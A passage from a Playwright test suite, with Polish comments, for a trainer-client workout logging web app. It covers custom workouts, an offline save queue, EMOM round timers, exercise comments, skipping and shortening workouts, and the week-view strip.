  await p.click('#ow-res [data-pkf]');                                              // tylko z filmem
  assert.deepEqual(await p.$$eval('#ow-res .ow-add', b => b.map(x => x.dataset.n)), ['Hammer Curl', 'EZ-Curl', 'Pull-up']);
  await p.click('#ow-res [data-pkb]'); await p.click('#ow-res [data-pkr="brzuch"]'); await p.click('#ow-res .ow-add[data-n="Plank"]');
  assert.equal(await p.textContent('#ow-res .pk-h b'), 'Brzuch');                // po dodaniu partia zostaje (można dodać kolejne)
  await owClick(p, '#ow-list [data-tm="3"]');
  assert.equal(await p.inputValue('#ow-list [data-i="3"][data-f="reps"]'), '30');
  assert.match(await p.textContent('#ow-list .ow-it:last-child'), /sek\./);
  // kolejne dotknięcie: dystans (3.12, np. Carry) → „metry”, 20; następne wraca do powtórzeń; zostaje na czas
  await owClick(p, '#ow-list [data-tm="3"]');
  assert.equal(await p.inputValue('#ow-list [data-i="3"][data-f="reps"]'), '20');
  assert.match(await p.textContent('#ow-list .ow-it:last-child'), /metry/);
  await owClick(p, '#ow-list [data-tm="3"]');
  assert.equal(await p.inputValue('#ow-list [data-i="3"][data-f="reps"]'), '10');
  await owClick(p, '#ow-list [data-tm="3"]');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, 'wlasny-partie-czas.png') });
  await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.equal((await p.$$('.card[data-card]')).length, 4);
  assert.equal(calls.filter(c => c.fn === 'addOwnUnit').pop().args[0].exercises[3].reps, '30 s');
  assert.match(await p.textContent('.card[data-card="4"] .set-head'), /sek\./);
  assert.equal(await p.getAttribute('.set[data-o="4"][data-s="1"] .reps', 'placeholder'), '30');
  assert.equal(await p.getAttribute('.card[data-card="3"] a.inf', 'href'), 'https://example.test/pu');
  assert.equal(await p.getAttribute('.card[data-card="1"] a.inf', 'href'), 'https://example.test/hc');   // dopisanie ćwiczenia nie gubi filmu wcześniejszych
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, 'wlasny-czas-trening.png'), fullPage: true });
  await p.reload(); await p.waitForSelector('.set');                            // po ponownym otwarciu trening jest (z serwera)
  await p.click('#nav [data-tab="plan"]');
  assert.match(await p.textContent('#plan'), /W1.*Własny · Ramiona.*własny.*4 ćwiczenia/s);
  assert.deepEqual(await a11y(p), []);
  // zapis, który nie doszedł (brak sieci), czeka w kolejce i jest widoczny po ponownym otwarciu, zanim serwer go dostanie
  await p.evaluate(() => { const q = qGet(); q.push({ fn: 'addOwnUnit', payload: { week: 1, day: 'W2', date: '2026-10-08', title: '', exercises: [{ name: 'Plank', sets: 3, reps: '30 s', kg: '' }] } }); qSet(q); });
  const before = calls.filter(c => c.fn === 'addOwnUnit').length;
  await p.reload(); await p.waitForSelector('.set'); await p.click('#nav [data-tab="plan"]');
  await p.evaluate(() => { WK = mondayOf('2026-10-08'); render(); });            // tydzień tej jednostki w pasku
  assert.match(await p.textContent('#plan'), /W2 Własny/);
  await p.waitForFunction(n => true, null); await p.waitForTimeout(300);
  assert.equal(calls.filter(c => c.fn === 'addOwnUnit').length, before + 1);      // kolejka wysłana po połączeniu
  assert.deepEqual(p.errors, []);
  await ctx.close();
  const off = Object.assign({}, data, { cfg: Object.assign({}, DATA.cfg, { own: false }) });   // Klienci „wlasne” = NIE
  const t2 = await page([], false, { data: off });
  await t2.p.goto(base + '?k=kabc'); await t2.p.waitForSelector('.set'); await t2.p.click('#nav [data-tab="plan"]');
  assert.equal(await t2.p.$('#own-new'), null);
  await t2.ctx.close();
});

test('Błędy aplikacji: zgłoszenie do arkusza, ten sam błąd raz dziennie', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.evaluate(() => { setTimeout(() => { throw new Error('test błędu'); }, 0); setTimeout(() => { throw new Error('test błędu'); }, 5); });
  await callsOf(calls, 'logError'); await p.waitForTimeout(300);   // drugie zgłoszenie miałoby czas dojść
  const e = calls.filter(c => c.fn === 'logError').map(c => c.args[0]);
  assert.equal(e.length, 1);
  assert.equal(e[0].kind, 'js'); assert.match(e[0].msg, /test błędu/);
  assert.equal(typeof e[0].ver, 'string');   // numer wersji z sw.js (pusty, gdy strona bez service workera)
  await ctx.close();
});

// --- 17.10: placeholder z planu, komentarz do ćwiczenia, EMOM, pominięcia i „Skróć trening”, zwijanie A/B/K, pasek tygodnia, sygnał ---
const R17 = (order, name, prio, sets, reps, kg, x) => Object.assign({ week: 1, day: 'T1', title: 'FBW', date: '2026-10-06', order, name, prio, sets, reps, pct: null, kg, rpe: 8, note: '', extra: 0, drop: 0, block: 'B1', group: '', swaps: [], infos: [] }, x || {});
const D17 = Object.assign({}, PRO, { plan: [R17(1, 'Przysiad', 'A', 2, '5', 100, { cut: 2, setsMin: 1 }), R17(2, 'Face Pull', 'B', 2, '12', 20), R17(3, 'EMOM Power Snatch from blocks', 'A', 3, '1', 60, { group: 'R' }),
  R17(4, 'Dead bug', 'K', 2, '10/str', 'BW'), R17(5, 'Plank', 'K', 2, '30 s', '', { cut: 1 })] });

test('Pole kg: propozycja z planu jako placeholder, ✓ przy pustym zapisuje plan, wpisana cyfra = nowa wartość, zaznaczenie przy fokusie', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: D17 });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.deepEqual(await p.$eval('.set[data-o="1"][data-s="1"] .kg', i => [i.value, i.placeholder, i.classList.contains('ph')]), ['', '100', true]);
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.deepEqual((({ kg, reps }) => ({ kg, reps }))(lastSet(calls)), { kg: 100, reps: 5 });
  assert.equal(await p.inputValue('.set[data-o="1"][data-s="1"] .kg'), '100');   // zrobiona: faktyczna wartość w pełnym kolorze
  await p.click('.set[data-o="1"][data-s="2"] .kg'); await p.keyboard.type('97.5');
  assert.equal(await p.inputValue('.set[data-o="1"][data-s="2"] .kg'), '97.5');  // bez kasowania propozycji
  await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.waitForTimeout(80);
  assert.equal(lastSet(calls).kg, 97.5);                                         // kropka i przecinek
  await p.click('.set[data-o="1"][data-s="1"] .kg'); await p.waitForTimeout(50);
  assert.deepEqual(await p.$eval('.set[data-o="1"][data-s="1"] .kg', i => [i.selectionStart, i.selectionEnd]), [0, 3]);   // całość zaznaczona
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Komentarz do ćwiczenia: zapis z serią (uwagi) i poprawka wszystkich serii (logNote), po ponownym otwarciu z Logu', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: D17 });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="2"]');
  // pusty komentarz: „⋯” → Komentarz otwiera okno, w karcie nic nie ma
  assert.equal(await p.isHidden('.card[data-card="2"] .exn'), true);
  await p.click('[data-more="2"]'); await p.click('#sheet [data-mnote]'); await p.waitForSelector('#nt');
  assert.equal(await p.textContent('#nt-ok'), 'Zapisz komentarz');
  assert.equal(await p.$('#nt-del'), null);
  assert.equal(await p.evaluate(() => document.activeElement.id), 'nt');
  await p.fill('.set[data-o="2"][data-s="2"] .kg', '22,5');                        // wpisana, niezapisana seria ma przetrwać zapis komentarza
  await p.fill('#nt', 'face pull 3×10 na TRX'); await p.click('#nt-ok'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.equal(calls.filter(c => c.fn === 'logNote').length, 0);                 // bez zapisanej serii: pójdzie z pierwszą
  assert.equal(await p.textContent('.card[data-card="2"] .exn-x'), 'face pull 3×10 na TRX');
  assert.equal(await p.inputValue('.set[data-o="2"][data-s="2"] .kg'), '22,5');
  await p.click('.set[data-o="2"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.equal(lastSet(calls).note, 'face pull 3×10 na TRX');
  // komentarz już jest: dotknięcie tekstu w karcie otwiera okno z tym samym komentarzem i go poprawia (nie dodaje drugiego)
  await p.click('.card[data-card="2"] .exn'); await p.waitForSelector('#nt');
  assert.equal(await p.inputValue('#nt'), 'face pull 3×10 na TRX');
  assert.equal(await p.textContent('#nt-ok'), 'Zapisz zmiany');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'komentarz-okno.png') }); }
  await p.fill('#nt', 'face pull 3×10 na TRX, guma'); await p.click('#nt-ok'); await p.waitForTimeout(80);
  assert.deepEqual(calls.find(c => c.fn === 'logNote').args[0], { week: 1, day: 'T1', order: 2, note: 'face pull 3×10 na TRX, guma' });
  assert.equal((await p.$$('.card[data-card="2"] .exn')).length, 1);
  assert.equal(await p.textContent('.card[data-card="2"] .exn-x'), 'face pull 3×10 na TRX, guma');
  // bez zmian w oknie = bez wysyłki; „Anuluj” też nic nie zmienia; „Usuń komentarz” czyści go w Logu i chowa w karcie
  await p.click('.card[data-card="2"] .exn'); await p.click('#nt-ok'); await p.waitForTimeout(50);
  await p.click('.card[data-card="2"] .exn'); await p.fill('#nt', 'coś innego'); await p.click('#sheet [data-close]'); await p.waitForTimeout(50);
  assert.equal(calls.filter(c => c.fn === 'logNote').length, 1);
  await p.click('.card[data-card="2"] .exn'); await p.click('#nt-del'); await p.waitForTimeout(80);
  assert.deepEqual(calls.filter(c => c.fn === 'logNote').pop().args[0], { week: 1, day: 'T1', order: 2, note: '' });
  assert.equal(await p.isHidden('.card[data-card="2"] .exn'), true);
  const again = Object.assign({}, D17, { logs: [{ id: 'robert|1|T1|2|1', cwiczenie: 'Face Pull', tydzien: 1, jednostka: 'T1', seria: 1, kg: 20, powt: 12, wykonane: 'TAK', typ: '', uwagi: 'z Logu' }] });
  const t = await page([], false, { data: again });
  await t.p.goto(base + '?k=kabc'); await t.p.waitForSelector('.card[data-card="2"] .exn');
  assert.equal(await t.p.textContent('.card[data-card="2"] .exn-x'), 'z Logu');
  assert.equal(await t.p.$eval('.card[data-card="2"] .exn', d => !d.hidden), true);
  await t.ctx.close();
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('EMOM: liczba rund = serie robocze (− / +), pełny ekran po starcie, ocena zapisuje rundę, koniec zegara po ostatniej minucie', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: D17 });
  await p.clock.install({ time: new Date('2026-10-06T16:00:00') });
  await p.addInitScript(() => { localStorage.setItem('emo_kabc', '{"prep":0,"cool":0}'); window.__vib = []; navigator.vibrate = v => { window.__vib.push(v); return true; }; });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.emom[data-emom="3"]');
  const box = '.emom[data-emom="3"]';
  assert.equal(await p.textContent(box + ' .em-of'), '/ 3');
  assert.equal(await p.isDisabled(box + ' .em-minus'), true);                    // nie mniej niż w planie
  await p.click(box + ' .em-plus');                                              // 4 rundy = 4 serie robocze
  assert.equal(await p.textContent(box + ' .em-cnt'), '4');
  assert.equal(await p.textContent(box + ' .em-of'), '/ 4');
  assert.equal((await p.$$('.set[data-o="3"][data-k="x"]')).length, 1);
  await p.click(box + ' .em-minus');
  assert.equal((await p.$$('.set[data-o="3"][data-k="x"]')).length, 0);
  await p.click(box + ' .em-plus');
  await p.click('[data-warm="3"]');                                              // rozgrzewka nie liczy się do rund
  assert.equal(await p.textContent(box + ' .em-cnt'), '4');
  await p.click(box + ' .em-go');                                                // start → pełny ekran
  await p.waitForSelector('#emfs');
  assert.match(await p.textContent('#emfs .ef-clk'), /1:00|0:5\d/);
  assert.equal(await p.textContent('#emfs .em-cnt'), '4');
  assert.deepEqual(await p.$$eval('#emfs [data-emrate]', b => b.map(x => x.textContent.trim())), ['● Łatwo', '● Średnio', '● Walka', '✖ Spalone']);
  await p.click('#emfs [data-emrate="L"]'); await p.clock.runFor(60000);
  await p.click('#emfs [data-emkg="2.5"]');                                      // następna runda 62,5 kg
  await p.click('#emfs [data-emrate="S"]'); await p.clock.runFor(60000);
  await p.click('#emfs [data-emrate="X"]'); await p.clock.runFor(60300);
  assert.equal(await p.textContent('#emfs .ef-m'), '4');
  assert.deepEqual(await p.$$eval('#emfs .ef-seg i', l => l.map(x => x.className)), ['g', 'y', 'x', 'now']);
  assert.equal(await p.textContent(box + ' .em-n'), '3');
  assert.equal(await p.isHidden('#rest'), true);                                 // EMOM ma zegar minut zamiast przerwy
  const sets = calls.filter(c => c.fn === 'logSet' && c.args[0].order === 3 && /^\d+$/.test(String(c.args[0].set))).map(c => c.args[0]);
  assert.deepEqual(sets.map(s => s.set + ':' + s.kg + '×' + s.reps + ':' + (s.done ? '✓' : '') + s.rpe + s.ocena + s.typ), ['1:60×1:✓7L', '2:62.5×1:✓8S', '3:62.5×1:✓XFAIL']);   // EMOM: 🟡 nad planem nie cofa ciężaru do planu (22.12)
  assert.ok(await p.evaluate(() => window.__vib.filter(v => Array.isArray(v) && v[0] === 250).length >= 3));   // sygnał co minutę
  // czwarta minuta mija → koniec zegara (4 rundy), widok końca z „+ 1 runda”
  await p.clock.runFor(60000);
  await p.waitForSelector('#emfs.end');
  assert.match(await p.textContent('#emfs .ef-r'), /Zrobione rundy3 · 60–62,5 kg/);
  assert.equal(await p.textContent(box + ' .em-t'), '–');
  await p.click('#emfs [data-emmore="1"]');                                      // +1 runda: zegar wraca od minuty 5
  assert.equal(await p.$eval('#emfs', e => e.className), '');
  assert.equal(await p.textContent('#emfs .ef-m'), '5');
  assert.equal(await p.textContent(box + ' .em-of'), '/ 5');
  await p.click('#emfs [data-emrate="L"]'); await p.clock.runFor(700);
  await p.click('#emfs [data-emrate="L"]');
  assert.equal(await p.textContent(box + ' .em-n'), '5');
  await p.click('#emfs .ef-x');                                                  // zmniejsz
  assert.equal(await p.$('#emfs'), null);
  await p.click(box + ' .em-go');                                                // pauza w karcie
  assert.match(await p.textContent(box + ' .em-t'), /^pauza/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('EMOM: odliczanie, pauza, start od rundy, cooldown, poprawka rundy w trakcie; ciężar z ostatniej rundy po przerysowaniu', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: D17 });
  await p.clock.install({ time: new Date('2026-10-06T16:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.emom[data-emom="3"]');
  const box = '.emom[data-emom="3"]', F = '#emfs ', kgs = () => p.$$eval('.set[data-o="3"][data-k="p"] .kg, .set[data-o="3"][data-k="x"] .kg', l => l.map(i => i.value || '(' + i.dataset.ph + ')'));
  const shot = async n => { if (process.env.SCREENS === '0') return; fs.mkdirSync(SCREENS, { recursive: true }); for (const c of ['light', 'dark']) { await p.emulateMedia({ colorScheme: c }); await p.screenshot({ path: path.join(SCREENS, `emom-${n}-${c}.png`) }); } await p.emulateMedia({ colorScheme: 'light' }); };
  assert.equal(await p.getAttribute(box + ' [data-emo="prep"][data-v="10"]', 'aria-pressed'), 'true');   // domyślnie 10 s, bez cooldownu
  assert.equal(await p.getAttribute(box + ' [data-emo="cool"][data-v="0"]', 'aria-pressed'), 'true');
  await p.click(box + ' [data-emo="cool"][data-v="1"]');
  await p.$eval(box, b => b.scrollIntoView({ block: 'center' })); assert.deepEqual(await a11y(p), []); await shot('karta');
  await p.click(box + ' .em-go'); await p.waitForSelector(F + '[data-emgo="now"]');
  assert.match(await p.textContent(F + '.ef-clk'), /^(9|10)$/);
  assert.equal(await p.isHidden(box + ' .em-set'), true);
  await p.clock.runFor(4000); assert.match(await p.textContent(F + '.ef-clk'), /^[5-7]$/);
  assert.deepEqual(await a11y(p), []); await shot('start');
  await p.clock.runFor(6300); await p.waitForSelector(F + '[data-emgo="pause"]');
  assert.equal(await p.textContent(F + '.ef-m'), '1');
  await p.click(F + '[data-emkg="2.5"]'); await p.click(F + '[data-emkg="2.5"]');
  await p.click(F + '[data-emrate="S"]');                                        // 65 kg 🟡 nad planem 60
  assert.deepEqual(await kgs(), ['65', '(65)', '(65)']);
  assert.match(await p.textContent(F + '.ef-r .t'), /Runda 2 · jak runda 165 kg × 1/);
  // pauza: zegar stoi, „Wznów” od tej samej sekundy
  await p.clock.runFor(20000); await p.click(F + '[data-emgo="pause"]');
  const at = await p.textContent(F + '.ef-clk'); await p.clock.runFor(90000);
  assert.equal(await p.textContent(F + '.ef-clk'), at);
  assert.match(await p.textContent(F + '.ef-r .t'), /1 z 3/); assert.deepEqual(await a11y(p), []); await shot('pauza');
  await p.click(F + '[data-emgo="resume"]');
  const secs = t => t.split(':').reduce((a, x) => a * 60 + +x, 0), gone = secs(at) - secs(await p.textContent(F + '.ef-clk'));
  assert.ok(gone >= 0 && gone <= 2, 'po wznowieniu od ' + at + ' ubyło ' + gone + ' s');   // zegar już biegnie, sekunda może przeskoczyć
  // przerysowanie treningu (odświeżenie danych) nie cofa ciężaru do planu
  await p.click(F + '.ef-x'); await p.evaluate(() => render());
  assert.deepEqual(await kgs(), ['65', '(65)', '(65)']);
  await p.click(box + ' .em-fs');
  // start od rundy 3: pełna minuta po odliczaniu, runda 2 zostaje pusta
  await p.click(F + '[data-emgo="pause"]'); await p.click(F + '[data-emr="1"]'); await p.click(F + '[data-emr="1"]');
  assert.equal(await p.isDisabled(F + '[data-emr="1"]'), true);
  await p.click(F + '[data-emgo="resume"]'); await p.click(F + '[data-emgo="now"]');
  assert.equal(await p.textContent(F + '.ef-m'), '3');
  await p.click(F + '[data-emkg="2.5"]'); await p.click(F + '[data-emrate="L"]');
  assert.deepEqual(await kgs(), ['65', '(65)', '67,5']);
  // poprawka rundy 1 w trakcie: zapis od razu, propozycja rundy 2 bez zmian
  await p.click(F + '[data-emfx="-1"]'); assert.match(await p.textContent(F + '.ef-r .t'), /Poprawiasz rundę 1/);
  assert.equal(await p.isDisabled(F + '[data-emfx="-1"]'), true);
  assert.equal(await p.getAttribute(F + '[data-emrate="S"]', 'aria-pressed'), 'true');
  assert.deepEqual(await a11y(p), []); await shot('poprawka');
  await p.click(F + '.skb'); await p.click('#sheet [data-skok="0.25"]');          // skok 0,25 kg działa też na pełnym ekranie, zegar idzie dalej
  assert.equal(await p.textContent(F + '[data-emkg="0.25"]'), '+0,25');
  await p.click(F + '.skb'); await p.click('#sheet [data-skok="2.5"]');
  await p.click(F + '[data-emkg="-2.5"]'); await p.click(F + '[data-emrate="W"]'); await p.waitForTimeout(80);
  assert.deepEqual((({ set, kg, ocena, rpe }) => ({ set: +set, kg, ocena, rpe }))(lastSet(calls)), { set: 1, kg: 62.5, ocena: 'W', rpe: 9 });
  assert.deepEqual(await kgs(), ['62,5', '(65)', '67,5']);
  assert.match(await p.textContent(F + '.ef-r .t'), /^Runda 2/);                 // po ocenie wraca bieżąca
  const sb = await p.locator(F + '.ef-seg').boundingBox();                       // dotknięcie kratki rundy 3
  await p.mouse.click(sb.x + sb.width * 0.85, sb.y + 20); assert.match(await p.textContent(F + '.ef-r .t'), /Poprawiasz rundę 3/);
  await p.click(F + '[data-emfx="-1"]');
  // koniec rund → cooldown 1 min, runda bez oceny do dopisania, potem koniec
  // 65 s, nie 60,5: zegar testu płynie też sam, a przy samym progu szybki komputer widział jeszcze (poprawne) 2:00 zamiast 1:5x
  await p.clock.runFor(65000); await p.waitForSelector('#emfs.cool');
  assert.match(await p.textContent('#emfs'), /Runda 2 bez oceny/);
  await p.click(F + '[data-emrate="L"]'); await p.click(F + '[data-emgo="cool1"]');
  assert.match(await p.textContent(F + '.ef-clk'), /^1:5\d$/); assert.deepEqual(await a11y(p), []); await shot('cooldown');
  await p.clock.runFor(121000); await p.waitForSelector('#emfs.end');
  assert.equal(await p.evaluate(() => localStorage.getItem('em_kabc')), 'null');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Własny trening: „+ seria” bez limitu trenera i bez liczby; ćwiczenie z planu dalej wg limitu', async () => {
  const data = Object.assign({}, D17, { plan: [R17(1, 'Push Jerk', 'A', 3, '10', '', { day: 'W1', title: 'Własny', own: true, extra: null, group: 'P' })] });
  const { ctx, p } = await page([], false, { data });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('[data-extra="1"]');
  assert.equal((await p.textContent('[data-extra="1"]')).trim(), '+ seria');
  await p.click('[data-extra="1"]'); await p.click('[data-extra="1"]');
  assert.equal((await p.$$('.set[data-o="1"][data-k="x"]')).length, 2);
  assert.equal((await p.textContent('[data-extra="1"]')).trim(), '+ seria');
  assert.deepEqual(p.errors, []);
  await ctx.close();
  const b = await page([], false, { data: D17 });
  await b.p.goto(base + '?k=kabc'); await b.p.waitForSelector('.set[data-o="1"]');
  assert.equal(await b.p.$('[data-extra="1"]'), null);                            // dod_serie 0 w planie trenera
  await b.ctx.close();
});

test('Wibracje: osobny wyłącznik dotknięć, wejście z „⋯” treningu', async () => {
  const { ctx, p } = await page([], false, { data: D17 });
  await p.addInitScript(() => { window.__vib = []; navigator.vibrate = v => { window.__vib.push(v); return true; }; });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="2"]');
  await p.click('.set[data-o="2"][data-s="1"] .ok');
  assert.equal(await p.evaluate(() => window.__vib.includes(30)), true);
  await p.click('#umore'); await p.click('#u-sig'); await p.click('#sheet [data-sg="tap"]');
  assert.deepEqual(await a11y(p), []);
  await p.click('#sheet [data-close]'); await p.waitForSelector('#sheet', { state: 'hidden' });
  await p.evaluate(() => { window.__vib = []; });
  await p.click('.set[data-o="2"][data-s="2"] .ok');
  assert.equal(await p.evaluate(() => window.__vib.includes(30)), false);
  assert.equal(await p.evaluate(() => JSON.parse(localStorage.getItem('sg_kabc')).vib), true);   // sygnały zostają
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Pominięcie: B bez powodu, A/K z powodem; „Skróć trening” wg ciecie i serie_min; przywrócenie; zwijanie A/B/K', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: D17 });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('[data-more="2"]');
  assert.equal(await p.$('.card [data-skip]'), null);                             // v4: rzadkie akcje pod „⋯”, nie w karcie
  await p.click('[data-more="2"]');
  assert.equal(await p.textContent('#sheet [data-skip="2"]'), 'Pomiń');
  assert.equal(await p.locator('#sheet [data-skip="2"] svg.ik').count(), 1, 'Pomiń = ikona skip');
  await p.click('#sheet [data-skip="2"]'); await p.waitForTimeout(80);
  assert.equal(await p.isHidden('#sheet'), true);
  assert.deepEqual((({ set, typ, done, note }) => ({ set, typ, done, note }))(lastSet(calls)), { set: 0, typ: 'SKIP', done: false, note: '' });
  assert.equal(await p.$eval('.card[data-card="2"]', c => c.className.includes('skip') && c.className.includes('fold')), true);
  assert.equal(await p.textContent('.card[data-card="2"] .fsum'), 'pominięte');
  await p.click('[data-more="4"]'); assert.match(await p.textContent('#sheet [data-skip="4"]'), /Pomiń…/);
  await p.click('#sheet [data-skip="4"]'); assert.equal(await p.isDisabled('#sk-ok'), true);
  await p.click('#sheet [data-why="ból"]'); await p.fill('#sk-txt', 'kolano'); await p.click('#sk-ok'); await p.waitForTimeout(80);
  assert.equal(lastSet(calls).note, 'ból: kolano');
  // Skróć: Plank (ciecie 1) cały, Przysiad (ciecie 2) do serie_min 1
  await p.click('#umore'); await p.click('#cut'); await p.fill('#ct-min', '11'); await p.dispatchEvent('#ct-min', 'input');
  assert.deepEqual(await p.$$eval('#ct-out li', l => l.map(x => x.textContent)), ['Plank pomiń', 'Przysiad 2 → 1 seria']);
  await p.click('#ct-ok'); await p.waitForTimeout(80);
  const sk = calls.filter(c => c.fn === 'logSet' && c.args[0].typ === 'SKIP').map(c => c.args[0].order + ':' + c.args[0].note);
  assert.deepEqual(sk.slice(-2), ['5:brak czasu', '1:skrócone do 1 z 2 serii · brak czasu']);
  assert.equal((await p.$$('.set[data-o="1"][data-k="p"]')).length, 1);
  assert.match(await p.textContent('.card[data-card="1"] .skipped'), /Skrócone do 1 z 2/);
  assert.equal(await p.textContent('#st-sets'), '0/4');                          // 1 przysiad + 3 EMOM
  await p.click('.card[data-card="2"] .fold-b'); await p.click('[data-unskip="2"]'); await p.waitForTimeout(80);
  assert.deepEqual(calls.filter(c => c.fn === 'deleteSet').map(c => c.args[0].order + ':' + c.args[0].set), ['2:0']);
  assert.equal(await p.$('.card[data-card="2"].skip'), null);
  // zwijanie: K jak A/B — sama po ostatniej serii, także po ręcznym rozwinięciu, stan po odświeżeniu
  await p.click('.card[data-card="4"] .fold-b'); await p.click('[data-unskip="4"]'); await p.waitForTimeout(80);
  await p.click('.card[data-card="4"] .fold-b'); await p.click('.card[data-card="4"] .fold-b');   // ręcznie zwinięte i rozwinięte
  for (const s of [1, 2]) { await p.click(`.set[data-o="4"][data-s="${s}"] .ok`); await p.waitForTimeout(50); }
  await p.waitForSelector('.card[data-card="4"].fold', { timeout: 3000 });
  assert.match(await p.textContent('.card[data-card="4"] .fsum'), /2 z 2 serii · ✓/);
  for (const s of [1, 2]) { await p.click(`.set[data-o="2"][data-s="${s}"] .ok`); await p.waitForTimeout(50); }
  await p.$eval('.card[data-card="2"]', c => c.classList.remove('fold'));
  assert.equal(await p.$('.utools'), null);                                       // v39: akcje jednostki pod „⋯” w górnym pasku
  await p.click('#umore'); await p.click('#fold-all');
  assert.equal(await p.$eval('.card[data-card="2"]', c => c.classList.contains('fold')), true);
  await p.reload(); await p.waitForSelector('.card[data-card="4"]');
  assert.equal(await p.$eval('.card[data-card="4"]', c => c.classList.contains('fold')), true);
  assert.deepEqual(await a11y(p), []);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const w of [360, 412]) test(`Pasek tygodnia przy ${w} px: taśma dni, dziś na środku, dni ≥ 44 px, ◀ ▶, Dziś; sygnał przerwy w ustawieniach`, async () => {
  const { ctx, p } = await page([], false, { data: D17, scheme: w === 360 ? 'dark' : 'light' });
  await p.setViewportSize({ width: w, height: 800 });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#main .wk');
  const cells = await p.$$eval('#main .wk-d', c => c.map(x => x.getBoundingClientRect().width));
  assert.ok(cells.length > 7 && cells.every(c => c >= 44), JSON.stringify(cells));
  assert.equal(await p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), true);   // przewija się tylko taśma, nie strona
  // dzień na środku taśmy = dzień bieżącej jednostki albo dziś, większy od pozostałych
  const mid = await p.$eval('#main .wk-s', s => { const r = s.getBoundingClientRect(), x = r.left + r.width / 2;
    return [...s.querySelectorAll('.wk-d')].find(c => { const b = c.getBoundingClientRect(); return b.left <= x && b.right >= x; }).dataset.date; });
  assert.match(await p.textContent('#main .wk-t'), /Blok B1 · tydz\. bloku 1\s*05–11\.10/);
  assert.ok(mid >= '2026-10-05' && mid <= '2026-10-11', mid);
  await p.click('#main [data-wkd="1"]');
  await p.waitForFunction(() => /12–18\.10/.test(document.querySelector('#main .wk-t').textContent));
  await p.click('#main [data-wkd="0"]');
  assert.equal(await p.getAttribute('#main [data-wkd="0"]', 'aria-pressed'), 'true');
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.evaluate(() => { WK = null; render(); }); await p.screenshot({ path: path.join(SCREENS, `tydzien-${w}.png`) }); }
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.click('#r-set');
  assert.equal(await p.textContent('#sheet-t'), 'Dźwięk i wibracje');
  assert.equal(await p.getAttribute('#sheet [data-sg="sound"]', 'aria-pressed'), 'true');
  await p.click('#sheet [data-sg="pre"]');
  assert.equal(await p.evaluate(() => JSON.parse(localStorage.getItem('sg_kabc')).pre), true);
  await p.click('#sg-test');
  assert.ok(await p.evaluate(() => document.body.classList.contains('flash')));
  assert.deepEqual(await a11y(p), []);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Samsung Internet: podpowiedź „otwórz w Chrome”, „Rozumiem” chowa ją na stałe; w Chrome jej nie ma', async () => {
  const ua = 'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/26.0 Chrome/122.0.0.0 Mobile Safari/537.36';
  const { ctx, p } = await page([], false, { ua });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  assert.match(await p.textContent('.sbnote'), /otwórz link od trenera w Chrome/);
  assert.deepEqual(await a11y(p), []);
  await p.click('#sb-ok');
  assert.equal(await p.$('.sbnote'), null);
  await p.reload(); await p.waitForSelector('.set');
  assert.equal(await p.$('.sbnote'), null);
  await ctx.close();
  const c = await page([]);
  await c.p.goto(base + '?k=kabc'); await c.p.waitForSelector('.set');
  assert.equal(await c.p.$('.sbnote'), null);
  await c.ctx.close();
});

test('Bez planu: klient z dostępem robi własny trening, menu i zakładki działają', async () => {
  const calls = [], data = Object.assign({}, DATA, { plan: [], logs: [], sessions: [], exNames: [['Hammer Curl', 1], ['Back Squat', 1]] });
  const api = b => b.fn === 'getExNames' ? data.exNames : null;
  const { ctx, p } = await page(calls, false, { data, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#own-first');
  assert.match(await p.textContent('#main'), /Jeszcze nie masz planu/);
  assert.equal(await p.isVisible('#nav'), true);
  for (const t of ['plan', 'dysp', 'postep', 'trening']) { await p.click(`#nav [data-tab="${t}"]`); await p.waitForTimeout(60); }
  assert.deepEqual(await a11y(p), []);
  await p.click('#own-first'); await p.waitForFunction(() => EXN.list.length > 0);
  await owFill(p, '#ow-q', 'squat'); await p.click('#ow-res .ow-add[data-n="Back Squat"]');
  await p.click('#ow-save'); await p.waitForSelector('.set[data-o="1"]');
  assert.deepEqual((({ week, day }) => ({ week, day }))(calls.find(c => c.fn === 'addOwnUnit').args[0]), { week: 1, day: 'W1' });
  assert.match(await p.textContent('#title'), /Własny/);
